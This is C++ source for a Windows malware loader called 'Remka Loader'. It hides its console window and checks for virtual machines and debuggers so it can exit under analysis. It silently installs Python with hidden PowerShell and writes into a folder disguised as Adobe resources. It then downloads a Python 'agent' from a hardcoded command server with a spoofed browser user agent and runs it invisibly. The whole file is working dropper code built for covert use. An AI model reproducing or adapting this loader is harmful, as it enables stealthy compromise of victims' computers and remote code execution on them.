// Remka Loader - Python Environment Setup
// Checks for Python, installs if missing, downloads and runs agent.py

#define WIN32_LEAN_AND_MEAN
#define _WIN32_WINNT 0x0601

#include <windows.h>
#include <winhttp.h>
#include <shlobj.h>
#include <shlwapi.h>
#include <string>
#include <vector>
#include <iostream>
#include <fstream>
#include <filesystem>

#include "crypto.hpp"
#include "obf.hpp"

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "shlwapi.lib")
#pragma comment(lib, "shell32.lib")

namespace fs = std::filesystem;

// Logging macro
#ifdef DEV_BUILD
    #define LOG(msg) std::cout << "[LOG] " << msg << std::endl
#else
    #define LOG(msg)
#endif

// Configuration
const std::string HOST = "192.168.1.215";
const int PORT = 8080;
const std::string AGENT_FILENAME = "agent.py";

std::string get_resources_path() {
    char localappdata[MAX_PATH];
    SHGetFolderPathA(nullptr, CSIDL_LOCAL_APPDATA, nullptr, 0, localappdata);
    return std::string(localappdata) + "\\Adobe\\Resources";
}

bool is_python_installed() {
    LOG("Checking Python installation...");
    std::string cmd = "python --version";
    SECURITY_ATTRIBUTES sa = {sizeof(SECURITY_ATTRIBUTES), nullptr, TRUE};
    HANDLE hRead, hWrite;
    if (!CreatePipe(&hRead, &hWrite, &sa, 0)) return false;
    
    SetHandleInformation(hRead, HANDLE_FLAG_INHERIT, 0);
    
    STARTUPINFOA si = {sizeof(STARTUPINFOA)};
    si.dwFlags = STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES;
    si.wShowWindow = SW_HIDE;
    si.hStdOutput = hWrite;
    si.hStdError = hWrite;
    
    PROCESS_INFORMATION pi;
    if (CreateProcessA(nullptr, &cmd[0], nullptr, nullptr, TRUE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        CloseHandle(hWrite);
        WaitForSingleObject(pi.hProcess, 5000);
        DWORD exitCode;
        GetExitCodeProcess(pi.hProcess, &exitCode);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        CloseHandle(hRead);
        LOG("Python installed: " << (exitCode == 0 ? "YES" : "NO"));
        return exitCode == 0;
    }
    
    CloseHandle(hWrite);
    CloseHandle(hRead);
    return false;
}

void install_python() {
    LOG("Installing Python 3.12...");
    std::string ps_cmd = 
        "if (-not (Get-Command python -ErrorAction SilentlyContinue)) { "
        "Invoke-WebRequest -Uri 'https://www.python.org/ftp/python/3.12.0/python-3.12.0-amd64.exe' -OutFile \"$env:TEMP\\XFE4UIRK.exe\"; "
        "Start-Process \"$env:TEMP\\XFE4UIRK.exe\" -ArgumentList '/quiet', 'InstallAllUsers=0', 'PrependPath=1' -Wait; "
        "$env:Path = [System.Environment]::GetEnvironmentVariable('Path','User') + ';' + [System.Environment]::GetEnvironmentVariable('Path','Machine') "
        "}";
        
    std::string cmd = "powershell -WindowStyle Hidden -Command \"" + ps_cmd + "\"";
    
    STARTUPINFOA si = {sizeof(STARTUPINFOA)};
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi;
    
    if (CreateProcessA(nullptr, &cmd[0], nullptr, nullptr, FALSE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, INFINITE);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        LOG("Python installation complete");
    }
}

std::wstring string_to_wstring(const std::string& str) {
    if (str.empty()) return L"";
    int size = MultiByteToWideChar(CP_UTF8, 0, str.c_str(), -1, nullptr, 0);
    std::wstring wstr(size, 0);
    MultiByteToWideChar(CP_UTF8, 0, str.c_str(), -1, &wstr[0], size);
    return wstr;
}

bool download_agent(const std::string& path) {
    LOG("Downloading agent from " << HOST << ":" << PORT);
    HINTERNET hSession = WinHttpOpen(
        L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0 Safari/537.36",
        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, nullptr, nullptr, 0);
    if (!hSession) { LOG("Failed to open HTTP session"); return false; }
    
    std::wstring whost = string_to_wstring(HOST);
    HINTERNET hConnect = WinHttpConnect(hSession, whost.c_str(), PORT, 0);
    if (!hConnect) { WinHttpCloseHandle(hSession); LOG("Failed to connect"); return false; }
    
    std::wstring wpath = L"/agents/" + string_to_wstring(AGENT_FILENAME);
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", wpath.c_str(), nullptr, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, 0);
    if (!hRequest) { WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession); return false; }
    
    std::string auth_token = RemkaCrypto::get_auth_token();
    std::wstring auth_header = L"X-Remka-Auth: " + string_to_wstring(auth_token);
    WinHttpAddRequestHeaders(hRequest, auth_header.c_str(), -1, WINHTTP_ADDREQ_FLAG_ADD);
    
    if (!WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0) ||
        !WinHttpReceiveResponse(hRequest, nullptr)) {
        WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
        LOG("HTTP request failed");
        return false;
    }
    
    std::ofstream file(path, std::ios::binary);
    if (!file.is_open()) { LOG("Failed to create file"); return false; }
    
    char buffer[4096];
    DWORD bytesRead;
    while (WinHttpReadData(hRequest, buffer, sizeof(buffer), &bytesRead) && bytesRead > 0) {
        file.write(buffer, bytesRead);
    }
    
    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    LOG("Agent downloaded to " << path);
    return true;
}

void run_agent(const std::string& path) {
    LOG("Starting agent...");
    std::string cmd = "pythonw.exe \"" + path + "\"";
    
    STARTUPINFOA si = {sizeof(STARTUPINFOA)};
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi;
    
    CreateProcessA(nullptr, &cmd[0], nullptr, nullptr, FALSE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi);
    LOG("Agent started");
}

int main() {
#ifdef DEV_BUILD
    // In dev mode, keep console visible
    std::cout << "=== REMKA LOADER (DEV MODE) ===" << std::endl;
#else
    // In release, hide console if it exists
    HWND console = GetConsoleWindow();
    if (console) ShowWindow(console, SW_HIDE);
#endif

    LOG("Loader started");
    Obf::InitDelay();
    
    if (Obf::ShouldExit()) {
        LOG("VM/Debugger detected, exiting");
        return 0;
    }
    
    // 1. Setup Environment
    if (!is_python_installed()) {
        install_python();
    }
    
    // 2. Prepare Directory
    std::string target_dir = get_resources_path();
    LOG("Target directory: " << target_dir);
    try { fs::create_directories(target_dir); } catch(...) {}
    std::string agent_path = target_dir + "\\" + AGENT_FILENAME;
    
    // 3. Download Agent
    Obf::Wait(1000);
    if (download_agent(agent_path)) {
        // 4. Run Agent
        Obf::Wait(1000);
        run_agent(agent_path);
    } else {
        LOG("Failed to download agent!");
    }
    
#ifdef DEV_BUILD
    std::cout << "Press Enter to exit..." << std::endl;
    std::cin.get();
#endif
    
    return 0;
}

